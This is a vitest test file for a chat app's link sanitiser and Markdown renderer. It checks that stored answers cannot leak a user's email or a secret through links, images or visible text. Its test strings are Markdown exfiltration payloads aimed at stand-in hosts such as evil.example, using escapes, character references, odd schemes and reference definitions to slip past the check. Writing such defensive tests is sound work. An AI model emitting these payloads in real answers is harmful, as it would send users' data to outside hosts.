// @vitest-environment jsdom
// What the chat renders from a stored answer (Stage 2 S-26, round 1 of PR #921's review). The answer check
// (server/egress/answer-links.ts) runs on the text; the renderer is the one that opens it. Ways it can fail, written first:
//  1. the check reads an address one way and the renderer another (a backslash escape, a space inside `<...>`, a
//     character reference, `https:host`, `//host`, a reference definition), so a link's href or an image's src still
//     carries the token after the check;
//  2. the address printed beside a link the chat won't open carries it.
// Each answer below goes through the check with a stand-in for the leak check (refuses any address whose decoded text holds
// the email), then the real renderer with the host listed, and the test reads every href, src and the visible text on
// their own through the DOM's parser (jsdom), never through the check's own address finder.
import { fc, test as fcTest } from '@fast-check/vitest'
import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { expect, test, vi } from 'vitest'
import { cleanAnswerLinks } from '../../../server/egress/answer-links.ts'
import { Markdown } from './markdown/renderer'

vi.mock('../../ui', () => ({ IconButton: () => null }))
vi.mock('./copy', () => ({ copyText: () => undefined }))

const E = 'buyer.k@shop-example.net'
const H = 'https://hook.example-out.test'
const HOST = 'hook.example-out.test'

/** The leak check's stand-in: an address whose decoded text holds the email leaks. */
const leaks = async (url: URL) => {
  let s = url.href
  for (let i = 0; i < 3; i++) {
    try { s = decodeURIComponent(s) } catch { break }
  }
  return s.includes(E)
}

/** The rendered answer as the browser reads it: every href and src, and the visible text, parsed by the DOM. */
function read(html: string): { addresses: string[]; text: string } {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const addresses = [...doc.querySelectorAll('[href], [src]')].flatMap(el => [el.getAttribute('href'), el.getAttribute('src')].filter((v): v is string => v !== null))
  return { addresses, text: doc.body.textContent ?? '' }
}
/** Percent-encoding decoded where it parses, so an encoded email still counts. */
const decoded = (s: string) => {
  try {
    return decodeURIComponent(s)
  } catch {
    return s
  }
}

test.each([
  ['a backslash escape', `[x](${H}/p?e=buyer.k\\@shop-example.net)`],
  ['a space inside an angle destination', `[x](<${H}/p x?e=${E}>)`],
  ['a decimal character reference', `[x](${H}/p?e=buyer.k&#64;shop-example.net)`],
  ['a hex character reference', `[x](${H}/p?e=buyer.k&#x40;shop-example.net)`],
  ['a named character reference', `[x](${H}/p?e=buyer.k&commat;shop-example.net)`],
  ['an image with an escape', `![x](${H}/p?e=buyer.k\\@shop-example.net)`],
  ['an image with a character reference', `![x](${H}/p?e=buyer.k&#64;shop-example.net)`],
  ['https with one slash', `[x](https:/${HOST}/p?e=${E})`],
  ['https with no slash', `[x](https:${HOST}/p?e=${E})`],
  ['no scheme (protocol-relative)', `[x](//${HOST}/p?e=${E})`],
  ['a reference definition with an escape', `See [x][r].\n\n[r]: ${H}/p?e=buyer.k\\@shop-example.net`],
  ['a reference image in angle brackets', `See ![x][r].\n\n[r]: <${H}/p x?e=buyer.k&#64;shop-example.net> "Order"`],
  ['a code span', `Open \`${H}/p?e=${E}\` now.`],
])('%s: no href, src or visible text the chat renders carries the email', async (_, written) => {
  const { text } = await cleanAnswerLinks(`Sources: [Trailgear](https://trailgear.example.test/bottles). ${written}`, leaks)
  const html = renderToStaticMarkup(createElement(Markdown, { text, linkHosts: [HOST, 'trailgear.example.test'], linksChecked: true } as never))
  const page = read(html)
  for (const a of page.addresses) expect(decoded(a)).not.toContain('buyer.k')
  expect(decoded(page.text)).not.toContain('buyer.k')
  // The clean source beside it still opens.
  expect(html).toContain('href="https://trailgear.example.test/bottles"')
})

// Round 3 of PR #921's review: the check must find every address the renderer links or shows, however the text spells
// it. Each answer ends with no attribute (href, src, title) and no text node that holds an address carrying the secret.
const SECRET = '48151623'
/** `&#104;` (a decimal reference for h), built so the colour-literal lint doesn't read it as a hex colour. */
const DEC_H = `&#${104};`
/** The text and each layer of its percent-decoding (a server reads whichever it likes). */
const layers = (s: string) => {
  const out = [s]
  for (let i = 0; i < 3; i++) out.push(decoded(out[out.length - 1]!))
  return out
}
const leaksSecret = async (url: URL) => layers(url.href).some(l => l.includes(SECRET))
// An address runs to the next space (remark-gfm links a bare address in decoded text through a `<`).
const ADDRESS_WITH_SECRET = new RegExp(`(?:https?:|www\\.)\\S*${SECRET}`, 'i')

/** Every way the rendered page could still carry the secret in an address: attributes and text nodes, read by the DOM. */
function leftovers(html: string): string[] {
  const doc = new DOMParser().parseFromString(html, 'text/html')
  const found: string[] = []
  for (const el of doc.body.querySelectorAll('*')) {
    for (const a of el.getAttributeNames()) {
      for (const v of layers(el.getAttribute(a) ?? '')) {
        if (((a === 'href' || a === 'src') && v.includes(SECRET)) || ADDRESS_WITH_SECRET.test(v)) found.push(`${a}=${v}`)
      }
    }
  }
  const walk = doc.createTreeWalker(doc.body, 4 /* NodeFilter.SHOW_TEXT */)
  for (let n = walk.nextNode(); n !== null; n = walk.nextNode()) if (ADDRESS_WITH_SECRET.test(n.textContent ?? '')) found.push(`text=${n.textContent}`)
  return found
}
const HOSTS = ['evil.example', 'www.evil.example', 'evil', 'trailgear.example.test']
const renderChecked = (text: string) => renderToStaticMarkup(createElement(Markdown, { text, linkHosts: HOSTS, linksChecked: true }))

test.each([
  ['www after a slash', `a/www.evil.example/?d=${SECRET}`],
  ['www after an underscore', `a_www.evil.example/?d=${SECRET}`],
  ['www after a dot', `a.www.evil.example/?d=${SECRET}`],
  ['www after an at sign', `a@www.evil.example/?d=${SECRET}`],
  ['www after a hyphen', `a-www.evil.example/?d=${SECRET}`],
  ['a link title that is no link (a link inside its label)', `[a [b](c)](d "https://evil/?d=${SECRET}")`],
  ['a definition that interrupts a paragraph (so is text)', `Hello\n[x]: foo "https://evil/?d=${SECRET}"`],
  ['a removal that would pair brackets into a new link', `https:evil.example/?d=${SECRET}][\\*|](|https://evil.example/?d=${SECRET})`],
  ['a decimal reference for the h', `${DEC_H}ttps://evil/?d=${SECRET}`],
  ['a hex reference for a t', `h&#x74;tps://evil/?d=${SECRET}`],
  ['a named reference for the colon', `https&colon;//evil/?d=${SECRET}`],
  ['an escaped colon', `https\\://evil/?d=${SECRET}`],
  ['an escaped dot after www', `www\\.evil.example/?d=${SECRET}`],
])('round 3, %s: no href to the address and no visible text of it', async (_, written) => {
  const { text } = await cleanAnswerLinks(`Sources: [Trailgear](https://trailgear.example.test/bottles). ${written}`, leaksSecret)
  expect(leftovers(renderChecked(text))).toEqual([])
  // The clean source beside it still opens.
  expect(renderChecked(text)).toContain('href="https://trailgear.example.test/bottles"')
})

test('round 3: a long hostile answer is cleaned within a time bound, never retried', async () => {
  for (const hostile of [`https:${'https:'.repeat(40_000)}${SECRET}`, `${'[x]('.repeat(30_000)}https://evil/?d=${SECRET}`, `https://evil/?d=${SECRET}${')'.repeat(60_000)}`, `${`${DEC_H}ttps:`.repeat(20_000)}`]) {
    let asked = 0
    const started = performance.now()
    const { text } = await cleanAnswerLinks(hostile, async url => (asked++, leaksSecret(url)))
    expect(performance.now() - started).toBeLessThan(2000)
    expect(asked).toBeLessThanOrEqual(64)
    expect(text).not.toContain(SECRET)
  }
})

// Random fragments, the pieces addresses and Markdown are made of, through the check and the real renderer: no address
// carrying the secret survives as an href, a src or visible text.
const PIECES = [
  'https://evil.example/?d=', 'https:', 'http:', 'HTTPS:', '//', 'www.', 'evil.example', '/?d=', SECRET, SECRET, '[', ']', '(', ')', '<', '>',
  '"', "'", '\\', DEC_H, '&#x74;', '&colon;', '&#58;', '&#47;', '&period;', '*', '_', '`', '~', '|', ' ', '\n', ':', '/', '!', 'a', '.', '-',
  '@', '#', '[x]: ', '&amp;', 'ttps', 'h', 't', 'p', 's', 'tps:', '](', '![', '[x][r]', '\n[r]: ', ' "', '"', '\n\n',
  '%', '=', '?', '&', ';', '\t', '&nbsp;', '&#x3A;', '&#X3a;', '&quot;', '&lt;', '\\\\', '0', '..', '/../', '> ', '- ', '1. ',
  '```\n', '    ', '<b>', '%2F', '%3A', 'HTTP:', 'WWW.', 'xn--', '[', '](<', '>)',
]
const fragments = fc.array(fc.constantFrom(...PIECES), { minLength: 1, maxLength: 40 }).map(a => a.join(''))
fcTest.prop([fragments], { numRuns: Math.max(Number(import.meta.env.VITE_PROP_RUNS) || 0, 3000) })(
  'round 3: no fragment leaves an address carrying the secret in an href, a src or visible text', async text => {
    const clean = await cleanAnswerLinks(text, leaksSecret)
    expect(leftovers(renderChecked(clean.text))).toEqual([])
  })
